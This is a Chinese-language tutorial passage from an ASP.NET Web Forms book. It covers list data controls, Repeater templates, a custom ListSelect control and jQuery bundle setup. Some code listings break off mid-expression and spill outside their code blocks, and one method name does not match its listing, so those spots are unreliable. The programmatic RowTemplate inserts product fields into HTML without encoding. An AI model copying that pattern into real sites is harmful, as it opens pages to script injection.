我们向 Web Form 添加了一些 jQuery 代码，以便在选中其他值时取消选中 `All` 复选框，并执行相反操作：当选中 `All` 时，取消选中所有其他值。我们在第 4 章中提供了 jQuery 的概述。



xhtml)，脚本本身相当简单——与本章相关的是我们定义的代码片段，用于将数据控件和代表“全部”值的`input`元素的 ID 值传递给脚本。生成元素的 ID 算法的可预测性以及声明式声明`ListItem`控件的能力，使得在客户端操作元素变得容易。

### 使用 DropDownList 控件

`DropDownList`控件生成一个`select`元素，并用`option`元素表示每个数据项。所有从`ListControl`类派生的数据控件都具有共同的特征，因此我们为`CheckBoxList`控件详细描述的许多内容也适用于`DropDownList`控件。为了演示`DropDownList`控件，我们在示例项目中添加了一个名为`Drop.aspx`的 Web 窗体；新文件的内容如清单 36-8 所示。

***清单 36-8***。`Drop.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Drop.aspx.cs" Inherits="Data.Drop" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <asp:DropDownList ID="drop" runat="server"
                    SelectMethod="GetProducts" AppendDataBoundItems="true">
                <asp:ListItem Selected="True" Text="All"/>
            </asp:DropDownList>
        </div>
        <div>
            Selection: <span id="selection" runat="server"></span>
        </div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

`DropDownList`控件没有定义除基类继承之外的任何额外属性。在示例中，我们再次将`AppendDataBoundItems`属性设置为`true`，这允许我们定义`ListItem`控件，并通过数据方法获取的数据项对其进行补充。您可以在清单 36-9 中看到我们如何实现代码隐藏类。

***清单 36-9***。`Drop.aspx.cs`文件的内容

```
using System;
using System.Collections.Generic;
using System.Linq;
using Data.Models.Repository;

namespace Data {
    public partial class Drop : System.Web.UI.Page {

        protected void Page_Load(object src, EventArgs args) {
            if (IsPostBack) {
                selection.InnerText = drop.SelectedValue;
            }
        }

        public IEnumerable<string> GetProducts() {
            return new Repository().Products.Select(p => p.Name);
        }
    }
}
```

`DropDownList`不支持模板，并且会以与`CheckBoxList`控件相同的方式将数据对象转换为`string`值，这意味着`ItemType`属性的值会被忽略，无需设置。

`DropDownList`控件创建一个仅允许单项选择的`select`元素（我们稍后将描述的`ListBox`控件会创建一个允许多项选择的`select`元素）。我们通过`SelectedValue`属性读取选定的值，并使用该值设置服务器端`span`元素的`InnerText`属性，如图 36-4 所示。

![9781430242543_Fig36-04.jpg](img/9781430242543_Fig36-04.jpg)

图 36-4。使用`DropDownList`控件

`DropDownList`控件比其他一些列表数据控件简单得多。它没有布局选项，并且创建的`option`元素没有`id`属性值，如下输出所示：

```
...
<select name="drop" id="drop">
    <option value="All">All</option>
    <option value="Kayak">Kayak</option>
    <option value="Lifejacket">Lifejacket</option>
    <option value="Soccer Ball">Soccer Ball</option>
    <option value="Corner Flags">Corner Flags</option>
    <option selected="selected" value="Stadium">Stadium</option>
    <option value="Thinking Cap">Thinking Cap</option>
    <option value="Unsteady Chair">Unsteady Chair</option>
    <option value="Human Chess Board">Human Chess Board</option>
    <option value="Bling-Bling King">Bling-Bling King</option>
</select>
...
```

### 使用 ListBox 控件

`ListBox`控件生成一个`select`元素，并对其应用`size`属性，使其显示多个值，并且可以设置为允许单项或多项选择。为了演示`ListBox`控件，我们创建了一个名为`List.aspx`的 Web 窗体，如清单 36-10 所示。

***清单 36-10***。`List.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="List.aspx.cs" Inherits="Data.List" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <asp:ListBox ID="list" runat="server" AppendDataBoundItems="true"
                SelectMethod="GetProducts" SelectionMode="Multiple">
                <asp:ListItem Selected="True" Text="All" />
            </asp:ListBox>
        </div>
        <div>
            Selection: <span id="selection" runat="server"></span>
        </div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

正如您所料，`ListBox`控件遵循与我们之前描述的两个控件类似的模式——但该控件定义了一些额外的属性，用于配置生成的`select`元素，如表 36-8 所示。

表 36-8。`ListBox`控件定义的属性

| 名称 | 描述 |
| --- | --- |
| `Rows` | 设置`select`元素上`size`属性的值，该值决定显示多少项。默认值为`4`。 |
| `SelectionMode` | 设置`select`元素上`multiple`属性的值。允许的值为`Single`（默认值，允许选择单个值）和`Multiple`（允许多项选择）。 |

在示例中，我们为`SelectionMode`属性指定了`Multiple`值，并接受了`Rows`属性的默认值，这意味着将显示四项。`ListBox`控件将数据方法生成的对象转换为`string`值，这意味着`ItemType`属性会被忽略（因此我们无需设置它）。在清单 36-11 中，您可以看到我们如何实现代码隐藏类。

***清单 36-11***。`List.aspx.cs`文件的内容

```
using System;
using System.Collections.Generic;
using System.Linq;
using System.Web.UI.WebControls;
using Data.Models.Repository;

namespace Data {
    public partial class List : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                List<string> selected = new List<string>();
                foreach (ListItem item in list.Items) {
                    if (item.Selected) {
                        selected.Add(item.Value);
                    }
                }
                selection.InnerText = String.Join(", ", selected.ToArray());
            }
        }

        public IEnumerable<string> GetProducts() {
            return new Repository().Products.Select(p => p.
```



我们必须使用 `Items` 属性返回的 `ListItem` 对象集合来确定用户选择了哪些 `option` 元素。这种方法适用于 `SelectionMode` 属性的 `Single` 和 `Multiple` 值。你可以通过启动应用程序并请求 `List.aspx` Web 窗体，查看 `ListBox` 控件生成的 HTML，如图 36-5 所示。

![9781430242543_Fig36-05.jpg](img/9781430242543_Fig36-05.jpg)

图 36-5. 使用 ListBox 控件

![image](img/sq.jpg) **警告** 你可以使用 `ListBox` 控件生成与 `DropDownList` 控件相同的 `select` 元素，只需将 `Rows` 属性设置为 `1`——但如果你这样做，必须将 `SelectionMode` 属性设置为 `Single`。HTML5 规范对于当 `SelectionMode` 设置为 `Multiple` 且 `Rows` 属性为 `1` 时应该发生什么描述得比较模糊，浏览器的反应也不一致。有些浏览器（如 Google Chrome）无论如何都会显示四个数据项（这可能是对规范最合理的解释），而其他浏览器（如 Internet Explorer）则会产生看起来像旋转框但行为怪异的东西。如果你希望显示单个数据项，请将 `SelectionMode` 属性设置为 `Single`，或者使用 `DropDownList` 控件。

`ListBox` 控件生成的 HTML 与 `DropDownList` 控件的输出类似，如下所示：

```
...
<select size="4" name="list" multiple="multiple" id="list">
    <option selected="selected" value="All">All</option>
    <option value="Kayak">Kayak</option>
    <option value="Lifejacket">Lifejacket</option>
    <option value="Soccer Ball">Soccer Ball</option>
    <option value="Corner Flags">Corner Flags</option>
    <option value="Stadium">Stadium</option>
    <option value="Thinking Cap">Thinking Cap</option>
    <option value="Unsteady Chair">Unsteady Chair</option>
    <option value="Human Chess Board">Human Chess Board</option>
    <option value="Bling-Bling King">Bling-Bling King</option>
</select>
...
```

### 列表数据控件作为丰富 UI 模型的一部分

我们在第 38 章中详细描述了丰富 UI 控件的工作方式，但你可以看到我们在 `DropDownList` 和 `ListBox` 控件中不喜欢的其中一个问题。这两个控件都会生成包含代表数据项的 `option` 元素的 `select` 元素——唯一的区别是应用于 `select` 元素的 `size` 和 `multiple` 属性的使用。我们不喜这种控件与其生成元素之间的分离。我们也不喜欢控件定义的属性与它们在 `select` 元素上关联的属性之间的分离——例如，为什么 `Rows` 控件属性要设置 `size` 元素属性的值？如果你想编写一个好的 Web 应用程序，就必须关注你生成的 HTML，而这些控件只会碍事。我们喜欢模型绑定和数据绑定功能，但不喜欢它们在控件中的封装方式——当然，我们真的不喜欢在控件中使用事件（我们将在第 38 章中更详细地讨论这一点）。正如我们在第 35 章中演示的——以及在本章末尾再次演示的——有更好的方法从数据生成 HTML 元素，包括创建自定义数据控件。为了完整性，我们在本章中描述了列表数据控件，但我们很少使用它们，并建议你采用我们描述的替代方法之一。

### 使用 RadioButtonList 控件

`RadioButtonList` 类似于我们在本章开头使用的 `CheckBoxList` 控件，但它将其生成的 `input` 元素的 `type` 属性设置为 `radio`。

我们创建了一个名为 `Radio.aspx` 的新 Web 窗体来演示此控件，你可以在清单 36-12 中看到该文件的内容。

**清单 36-12.** Radio.aspx 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Radio.aspx.cs" Inherits="Data.Radio" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px; } </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <asp:RadioButtonList ID="radio" runat="server"
                    RepeatDirection="Horizontal" RepeatColumns="3"
                    AppendDataBoundItems="true" SelectMethod="GetProducts">
                <asp:ListItem Selected="True" Text="All" />
            </asp:RadioButtonList>
        </div>
        <div>
            Selection: <span id="selection" runat="server"></span>
        </div>
        <button type="submit">Submit</button>
    </form>
</body>
</html>
```

`RadioButtonList` 控件支持与 `CheckBoxList` 控件相同的布局范围，我们在 Web 窗体中设置的属性创建了一个包含三列的表格，每列将包含一个 `input` 元素和一个 `label` 元素来表示一个数据项。同样，从数据方法获取的对象被转换为字符串值，因此我们在代码隐藏类中通过生成一个 `string` 数据序列来管理此过程，如清单 36-13 所示。

**清单 36-13.** Radio.aspx.cs 文件的内容

```
using System;
using System.Collections.Generic;
using System.Linq;
using Data.Models.Repository;

namespace Data {
    public partial class Radio : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                selection.InnerText = radio.SelectedValue;
            }
        }

        public IEnumerable<string> GetProducts() {
            return new Repository().Products.Select(p => p.Name);
        }
    }
}
```

单选按钮只允许选择一个值，这意味着我们可以通过 `SelectedValue` 属性获取用户的选择。你可以通过启动应用程序并请求 `Radio.aspx` Web 窗体，查看 `RadioButtonList` 控件生成的 HTML，如图 36-6 所示。

![9781430242543_Fig36-06.jpg](img/9781430242543_Fig36-06.jpg)

图 36-6. 使用 RadioButtonList 控件生成包含单选按钮的表格

### 使用 BulletedList 控件

`BulletedList` 控件会生成一个 `ol` 或 `ul` 元素，其中为每个数据对象包含一个 `li` 元素。我们创建了一个名为 `Bullet.aspx` 的新 Web 窗体，其内容如清单 36-14 所示。

**清单 36-14.** Bullet.aspx 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Bullet.aspx.cs" Inherits="Data.Bullet" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
</head>
<body>
    <form id="form1" runat="server">
        <asp:BulletedList ID="bullet" ItemType="System.String" SelectMethod="GetProducts"
            AppendDataBoundItems="true" BulletStyle="Square" runat="server">
            <asp:ListItem Selected="True" Text="All" />
        </asp:BulletedList>
    </form>
</body>
</html>
```

`ul` 和 `ol` 元素之间的选择是通过 `BulletStyle` 属性的值隐式进行的，该属性必须设置为表 36-9 中显示的值之一。

表 36-9.



### `BulletStyle` 属性的值

| 名称 | 描述 |
| --- | --- |
| `NotSet` | 创建一个未应用 `list-style-type` 属性的 `ul` 元素。 |
| `Numbered` `LowerAlpha` `UpperAlpha` `LowerRoman` `UpperRoman` | 创建一个 `ol` 元素，其 `list-style-type` CSS 属性设置为与 `BulletStyle` 值匹配。 |
| `Disc` `Circle` `Square` | 创建一个 `ul` 元素，其 `list-style-type` CSS 属性设置为与 `BulletStyle` 值匹配。 |
| `CustomImage` | 创建一个 `ul` 元素，其中由 `ButtonImageUrl` 属性指定的图像用作 `li` 元素的项目符号。 |

`BulletedList` 控件与其他列表数据控件以相同的方式消费和处理数据项，你可以在列表 36-15 中查看其代码隐藏类。

**列表 36-15.** `Bullet.aspx.cs` 文件的内容

```
using System.Collections.Generic;
using System.Linq;
using Data.Models.Repository;

namespace Data {
    public partial class Bullet : System.Web.UI.Page {

        public IEnumerable<string> GetProducts() {
            return new Repository().Products.Select(p => p.Name);
        }
    }
}
```

启动应用程序并请求 `Bullet.aspx` Web 窗体，即可看到 `BulletedList` 控件生成的 HTML，如图 36-7 所示。

![9781430242543_Fig36-07.jpg](img/9781430242543_Fig36-07.jpg)

图 36-7. 使用 `BulletedList` 控件生成列表

### 使用 `Repeater` 控件

我们对内置数据控件的感受从矛盾到敌意不等，但有一个例外：`Repeater` 控件。我们发现它非常有用，并将其应用于我们的大多数项目。它易于使用，支持模板，并且可用于从数据对象序列生成任何类型的内容。我们在本书中一直在使用 `Repeater` 控件，但在本节中，我们将解释其尚未演示的额外功能。

![image](img/sq.jpg) **提示** 除了我们在此描述的功能外，`Repeater` 控件还定义了专门用于支持通过模板创建的丰富 UI 控件的事件。我们将在第 38 章中向你展示这些事件的工作原理。

#### 我们的标准 `Repeater` 用法

我们将 `Repeater` 作为访问我们在第 35 章中描述的数据绑定功能的简单方法。我们设置 `ItemType` 和 `SelectMethod` 属性，并使用 `ItemTemplate` 定义我们希望为数据方法生成的每个对象生成的 HTML 片段。为了演示此模式，我们创建了 `Repeat.aspx` Web 窗体，你可以在列表 36-16 中看到它。

**列表 36-16.** 在 `Repeat.aspx` Web 窗体中应用 `Repeater` 控件

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Repeat.aspx.cs" Inherits="Data.Repeat" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
</head>
<body>
    <table>
        <tr><th>名称</th><th>类别</th><th>价格</th></tr>
        <asp:Repeater id="rep" ItemType="Data.Models.Product"
                SelectMethod="GetProducts" runat="server">
            <ItemTemplate>
                <tr>
                    <td><%#: Item.Name %></td>
                    <td><%#: Item.Category %></td>
                    <td><%#: Item.Price.ToString("F2") %></td>
                </tr>
            </ItemTemplate>
        </asp:Repeater>
    </table>
</body>
</html>
```

我们将静态元素放置在控件外部，仅使用 `Repeater` 为数据项生成 HTML 片段，在本例中为表格的行和单元格。

我们将 `ItemType` 属性设置为 `Product` 模型类，并指定应使用名为 `GetProducts` 的数据方法来获取数据项。你可以在列表 36-17 中看到我们如何实现代码隐藏类。

**列表 36-17.** `Repeat.aspx.cs` 代码隐藏文件的内容

```
using System;
using System.Collections.Generic;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class Repeat : System.Web.UI.Page {

        public IEnumerable<Product> GetProducts() {
            return new Repository().Products;
        }
    }
}
```

我们更喜欢使用支持模板的数据控件，因为这样在生成和显示数据方面提供了更大的自由度。我们可以像此处所做的那样直接从存储库返回数据对象，或者创建视图模型来传达数据的特定特征，并在存储库中的数据与我们要生成的 HTML 控件的要求之间建立桥梁（我们在第 35 章中向你展示了一个示例）。

#### 使用 `Repeater` 模板

在前面的示例中，我们只使用了 `ItemTemplate`，但 `Repeater` 控件支持更广泛的模板，如表 36-10 所述。

表 36-10. `Repeater` 控件定义的模板

| 名称 | 描述 |
| --- | --- |
| `HeaderTemplate` | 定义一个 HTML 片段，在处理数据项之前实例化一次。 |
| `FooterTemplate` | 定义一个 HTML 片段，在处理数据项之后实例化一次。 |
| `ItemTemplate` | 定义为每个数据项实例化的 HTML 片段。 |
| `AlternatingItemTemplate` | 定义用于交替数据项的 HTML 片段。 |
| `SeparatorTemplate` | 定义在数据项之间实例化的 HTML 片段。 |

我们可以使用这些模板将当前围绕 `Repeater` 控件的静态元素移动到模板中，并改变我们生成的输出，如列表 36-18 所示。

**列表 36-18.** 在 `Repeat.aspx` 文件中应用模板

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Repeat.aspx.cs" Inherits="Data.Repeat" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
</head>
<body>
    <asp:Repeater ItemType="Data.Models.Product"
            SelectMethod="GetProducts" runat="server">
        <HeaderTemplate>
            <table>
                <tr><th>名称</th><th>类别</th><th>价格</th></tr>
        </HeaderTemplate>
        <FooterTemplate>
            </table>
        </FooterTemplate>
        <ItemTemplate>
            <tr>
                <td><%#: Item.Name %></td>
                <td><%#: Item.Category %></td>
                <td><%#: Item.Price.ToString("F2") %></td>
            </tr>
        </ItemTemplate>
        <AlternatingItemTemplate>
            <tr class="alternate">
                <td><%#: Item.Name %></td>
                <td><%#: Item.Category %></td>
                <td><%#: Item.Price.ToString("F2") %></td>
            </tr>
        </AlternatingItemTemplate>
    </asp:Repeater>
</body>
</html>
```

我们将开头的 `table` 标签移到了 `HeaderTemplate` 中，将结尾标签移到了 `FooterTemplate` 中。我们还添加了一个 `AlternatingItemTemplate`，在其中生成一个属于 `alternate` 类的表格行，我们在本章前面的 `Styles.css` 文件中为此类定义了 CSS 样式。



移动`table`标签不会产生任何影响，但交替模板可用于使表格更易读，通过为每一行提供更清晰的视觉提示——这正是我们在示例中所做的。您可以通过启动应用程序并请求`Repeat.aspx`Web 窗体来查看效果，如图 36-8 所示。  
![9781430242543_Fig36-08.jpg](img/9781430242543_Fig36-08.jpg)  
图 36-8：高亮交替表格行  
![image](img/sq.jpg) **提示**：在第 35 章中，我们演示了无法从`Repeater`生成服务器端元素的内容。使用`HeaderTemplate`和`FooterTemplate`功能并不能解决此问题——根本问题在于服务器端控件对其内容有严格预期。我们在第 35 章中提供了几种替代技术，您需要使用其中一种来解决此问题。

### 以编程方式创建模板

到目前为止，我们向您展示的所有模板都是声明式创建的，但通过以编程方式创建模板，我们可以更好地控制内容的生成方式；为此，我们创建并实例化`ITemplate`接口的实现，该接口在第 35 章中已描述。这是一种可应用于任何支持模板的数据控件的技术，尽管我们通常更倾向于声明式模板，因为编程方式所需的代码可能难以阅读。为了演示如何创建编程式模板，我们更新了`Repeat.aspx`Web 窗体，如清单 36-19 所示。

***清单 36-19***：在`Repeat.aspx`文件中准备以编程方式设置模板

```
<%@ Page Language="C#" AutoEventWireup="true" 
    CodeBehind="Repeat.aspx.cs" Inherits="Data.Repeat" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
</head>
<body>
    <asp:Repeater id="rep" ItemType="Data.Models.Product" 
            SelectMethod="GetProducts" runat="server">
        <HeaderTemplate>
            <table>
                <tr><th>Name</th><th>Category</th><th>Price</th></tr>
        </HeaderTemplate>
        <FooterTemplate>
            </table>
        </FooterTemplate>
    </asp:Repeater>
</body>
</html>
```

我们移除了`ItemTemplate`和`AlternatingItemTemplate`元素，以便为`Repeater`控件提供我们自定义的`ITemplate`实现，您可以在清单 36-20 中看到。

***清单 36-20***：在`Repeat.aspx.cs`文件中以编程方式创建模板

```
using System;
using System.Collections.Generic;
using Data.Models;
using Data.Models.Repository;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace Data {
    public partial class Repeat : System.Web.UI.Page {

        protected void Page_Load(object src, EventArgs args) {
            rep.ItemTemplate = new RowTemplate();
        }

        public IEnumerable<Product> GetProducts() {
            return new Repository().Products;
        }
    }

    public class RowTemplate : ITemplate {
        public void InstantiateIn(Control container) {
            Literal lit = new Literal();
            container.Controls.Add(lit);
            container.DataBinding += (src, args) => {
                IDataItemContainer dc = ((IDataItemContainer)container);
                Product product = (Product)dc.DataItem;
                lit.Text = 
                    string.Format("<tr {0}><td>{1}</td><td>{2}</td><td>{3}</td></tr>",
                    dc.DataItemIndex % 2 == 1 ? "class=\"alternate\"" : string.Empty,
                    product.Name, product.Category, product.Price.ToString("F2"));
            };
        }
    }
}
```

我们定义了一个名为`RowTemplate`的新类，它实现了`ITemplate`接口。当调用`InstantiateIn`方法（在第 35 章中已描述）时，我们创建一个新的`Literal`控件并将其添加到容器中。`Literal`控件是一个文本占位符，我们在第 38 章中对其进行了描述——它并非我们经常需要的东西，但在这种情况下非常有用，因为我们需要创建一个控件，以便在触发`DataBinding`事件时用某些内容更新它。我们在第 35 章中提到了此事件；当控件执行数据绑定时会触发该事件，我们将其用作信号，通过`IDataContainer`接口（也在第 35 章中描述）获取数据对象及其在序列中的位置。然后，我们使用字符串组合来创建表格行，插入`Product`对象中的属性值，并为交替行设置`class`属性。

![image](img/sq.jpg) **提示**：对于此技术，我们可以使用任何容器控件，但我们使用`Literal`，因为我们不想向`Repeater`生成的输出中添加任何新元素——这可能会导致意外问题，尤其是与 CSS 选择器相关的问题。

您可以看出我们为什么更倾向于声明式模板。编程式方法允许我们将两个声明式模板合并为一个类，但任何使用 C#语句生成 HTML 的尝试都会产生难以阅读且难以维护的结果。我们的一般方法是尽可能在 ASPX 文件中声明 HTML，并建议您也这样做。

当同一个冗长且复杂的模板在应用程序的多个位置应用时，我们*确实*发现此技术很有用。尽管我们不喜欢复杂的代码，但我们同样不喜欢在多个地方重复相同的 HTML 元素，而创建一个单一模板有助于减少重复。（我们还通过创建一个包含数据控件和共享模板的用户控件来解决此问题——我们的选择取决于模板的复杂程度。模板越复杂，我们越倾向于创建控件。）

### 综合应用

我们非常不喜欢列表数据控件将数据方法获取的对象渲染为字符串的方式。我们更倾向于使用模板，但——正如您所见——在生成`option`元素时，这并不总是一个优雅的解决方案，因为我们会陷入处理`selected`属性的困境，该属性在元素上存在时会导致某个值被选中。

为了结束本章，我们将向您展示一个自定义数据控件，它实现了内置列表数据控件应该做的事情——它正确地支持来自数据方法的`ListItem`对象。`ListItem`对象包含我们轻松生成`option`元素所需的所有信息，并且使用起来非常简单。我们在`Controls`文件夹中创建了一个名为`ListSelect.cs`的类文件，其内容如清单 36-21 所示。

***清单 36-21***：`Controls/ListSelect.cs`文件的内容

```
using System;
using System.Collections;
using System.Linq;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace Data.Controls {

    public class ListSelect : DataBoundControl  {
        private ListItemDetails[] dataItems;
        private string selectedCategory;

        public ListSelect() {
            Load += (src, args) => {
                dataItems = ViewState["data"] as ListItemDetails[];
                if (dataItems == null) {
                    DataBind();
                }
            };
        }

        public string Value {
            get { return Context.
```



`Request.Form[GetId("listSelect")] ?? selectedCategory; }  
}  
protected override void PerformDataBinding(IEnumerable data) {  
    ViewState["data"] = dataItems  
        = ListItemDetails.Create(data.Cast<ListItem>().ToArray(),  
            out selectedCategory);  
}  

protected override void RenderContents(HtmlTextWriter writer) {  
    writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("listSelect"));  
    writer.RenderBeginTag(HtmlTextWriterTag.Select);  

    foreach (ListItemDetails item in dataItems) {  
        if (Value == item.Value) {  
            writer.AddAttribute(HtmlTextWriterAttribute.Selected, "selected");  
        }  
        writer.AddAttribute(HtmlTextWriterAttribute.Value, item.Value);  
        writer.RenderBeginTag(HtmlTextWriterTag.Option);  
        writer.Write(item.Text);  
        writer.RenderEndTag();  
    }  
    writer.RenderEndTag();  
}  

protected string GetId(string name) {  
    return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);  
}  
}  

[Serializable]  
public class ListItemDetails {  
    public static ListItemDetails[] Create(ListItem[] items, out string selected) {  
        ListItemDetails[] result = new ListItemDetails[items.Length];  
        selected = null;  
        for (int i = 0; i < items.Length; i++) {  
            if (items[i].Selected) {  
                selected = items[i].Value;  
            }  
            result[i] = new ListItemDetails {  
                Text = items[i].Text,  
                Value = items[i].Value,  
                Selected = items[i].Selected  
            };  
        }  
        return result;  
    }  
    public string Text { get; set; }  
    public string Value { get; set; }  
    public bool Selected { get; set; }  
}  
}
```

这个类是对我们在第 35 章中创建的 `DataSelect` 控件的一个变体，修改后支持从数据方法处理 `ListItems`，而不是使用模板。为了将显示的数据存储为视图状态，我们不得不定义一个名为 `ListItemDetails` 的类——因为 `ListItem` 类没有用 `Serializable` 特性进行修饰。我们不会深入探讨这个类的细节，因为我们已经介绍了它所依赖的其他特性，但最重要的特性是，选中的 `option` 元素最初取自数据方法获得的 `ListItem` 对象的 `Selected` 属性，但在后续请求中，则取自用户的选择。我们创建了一个名为 `ListSelectDemo.aspx` 的 Web 窗体来演示 `ListSelect` 控件，你可以在清单 36-22 中看到该文件的内容。

***清单 36-22***.  ListSelectDemo.aspx 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="ListSelectDemo.aspx.cs" Inherits="Data.ListSelectDemo" %>

<%@ Register TagPrefix="CC" Assembly="Data" Namespace="Data.Controls" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <table>
                <tr><th>名称</th><th>类别</th><th>价格</th></tr>
                <asp:Repeater id="rep" ItemType="Data.Models.Product"
                        SelectMethod="GetProducts" runat="server">
                    <ItemTemplate>
                        <tr>
                            <td><%#: Item.Name %></td>
                            <td><%#: Item.Category %></td>
                            <td><%#: Item.Price.ToString("F2") %></td>
                        </tr>
                    </ItemTemplate>
                </asp:Repeater>
            </table>
        </div>
        <div>
            <CC:ListSelect id="ls" ItemType="System.Web.UI.WebControls.ListItem"
                SelectMethod="GetCategories" runat="server" />
        </div>
        <button type="submit">提交</button>
    </form>
</body>
</html>
```

该 Web 窗体包含了我们标准用法：使用 `Repeater` 控件在表格中显示 `Product` 对象，以及 `ListSelect` 控件。在清单 36-23 中，你可以看到我们如何在代码隐藏类中定义数据方法，包括 `GetCategories` 方法，该方法能够通过 `ListItem` 指定最初选中的 `option` 元素。

***清单 36-23***.  ListSelectDemo.aspx.cs 文件的内容

```
using System.Collections.Generic;
using System.Linq;
using System.Web.ModelBinding;
using System.Web.UI;
using System.Web.UI.WebControls;
using Data.Models;
using Data.Models.Repository;

namespace Data {
    public partial class ListSelectDemo : System.Web.UI.Page {

        public IEnumerable<Product> GetProducts(
                [Control("ls", "Value")] string category) {
            var data = new Repository().Products;
            return category == "All"?  data : data.Where(p => p.Category == category);
        }

        public IEnumerable<ListItem> GetCategories() {
            return new Product[] { new Product { Category = "All" } }
                .Concat((new Repository().Products
                .GroupBy(p => p.Category).Select(g => g.First())
                .OrderBy(c => c.Category)))
                .Select(c => {
                    return new ListItem {
                        Text = c.Category, Selected = (c.Category == "Chess")
                    };
                });
        }
    }
}
```

我们使用 LINQ 创建了一个有序的 `ListItem` 对象序列；该序列包含一个 `All` 值，并且——任意地——指定了当首次请求该 Web 窗体时，应选中 `Chess` 类别，如图 36-9 所示。

![9781430242543_Fig36-09.jpg](img/9781430242543_Fig36-09.jpg)

图 36-9. 创建一个操作 `ListItem` 对象的数据控件

### 总结

在本章中，我们向你介绍了第一组数据控件。我们不经常使用列表数据控件，因为我们发现对于这类目的，编写自定义控件相当简单——这就是为什么我们在本章和第 35 章中向你展示了我们最常编写的两个典型自定义控件。`Repeater` 控件则不同——我们经常使用并且非常喜欢它，我们建议你深入了解它，因为它提供了那种务实的数据支持，这是构建优秀 ASP.NET Web 应用程序的基石。在下一章中，我们将向你介绍复杂数据控件。

## 第 37 章

![image](img/frontdot.jpg)

# 复杂数据控件

在本章中，我们继续介绍 ASP.NET 框架中包含的内置数据控件，转向*复杂数据控件* `FormView` 和 `ListView`，它们能够创建、删除和编辑数据。我们将更详细地介绍其中一个控件——`FormView`——因为复杂数据控件共享共同的设计，了解其中一个可以应用于另一个。`FormView` 控件用于显示单个数据对象的值，而 `ListView` 控件用于显示多个数据对象，通常以网格形式排列。

### 准备示例项目

我们将继续使用在第 35 章中创建的 `Data` 项目，但我们需要为本章中描述的控件做一些准备工作。



### 准备脚本管理

更复杂的数据控件依赖于 jQuery，并且需要一些特定的配置才能正常工作。我们需要 `Microsoft ASP.NET Web Optimization Framework` 包，我们在第 8 章中首次使用了它。从 Visual Studio 的“项目”菜单中选择“管理 NuGet 包”，点击“联机”类别，找到该包（最简单的方法是搜索 `optimization`）。安装此包后，NuGet 将自动安装它所依赖的包。

该包包含了我们实现*捆绑*功能所需的程序集，该功能允许我们优化脚本库和 CSS 样式表的管理方式。我们将在第 4 部分中解释捆绑，但目前我们只需要进行设置，以便以一种数据控件可以发现的方式注册 jQuery 脚本库。我们创建了一个 `App_Start` 文件夹，并在其中添加了一个名为 `BundleConfig.cs` 的类文件，其内容见清单 37-1。

***清单 37-1***. `App_Start/BundleConfig.cs` 文件的内容

```
using System.Web.Optimization;
using System.Web.UI;

namespace Data {
    public class BundleConfig {

        public static void RegisterBundles(BundleCollection bundles) {
            bundles.Add(new ScriptBundle("∼/bundles/jquery")
                .Include("∼/Scripts/jquery-{version}.js"));

            ScriptManager.ScriptResourceMapping.AddDefinition("jquery",
                new ScriptResourceDefinition { Path = "∼/bundles/jquery" });
        }
    }
}
```

控件使用 `ScriptManager` 类来管理 JavaScript 库——新的捆绑功能与 `ScriptManager` 之间存在一些重叠，我们将在第 4 部分中解释。我们添加到 `RegisterBundles` 方法中的语句允许数据控件确保将 jQuery 库添加到响应中。我们还向项目添加了一个全局应用程序类，用于调用 `ScriptConfig` 类中的 `RegisterScripts` 方法，你可以在清单 37-2 中看到 `Global.asax.cs` 文件的内容。

***清单 37-2***. `Global.asax.cs` 文件的内容

```
using System;
using System.Web.Optimization;
using System.Web.UI;

namespace Data {
    public class Global : System.Web.HttpApplication {

        protected void Application_Start(object sender, EventArgs e) {
            BundleConfig.RegisterBundles(BundleTable.Bundles);
        }
    }
}
```

我们遵循了使用 `App_Start` 文件夹和全局应用程序类来执行设置的惯例，沿用了我们在第 2 部分中设置 URL 路由功能时建立的相同模式。

### 扩展 CSS

我们为本章在 `Styles.css` 文件中添加了一些额外的 CSS，如清单 37-3 所示。

***清单 37-3***. 向 `Styles.css` 文件添加样式

```
body { font-family: "Arial Narrow", sans-serif;}
div { margin-bottom: 10px; }
th, td { text-align: left; }
td { padding-bottom: 5px; }
th, table { border-bottom: solid thin black; }
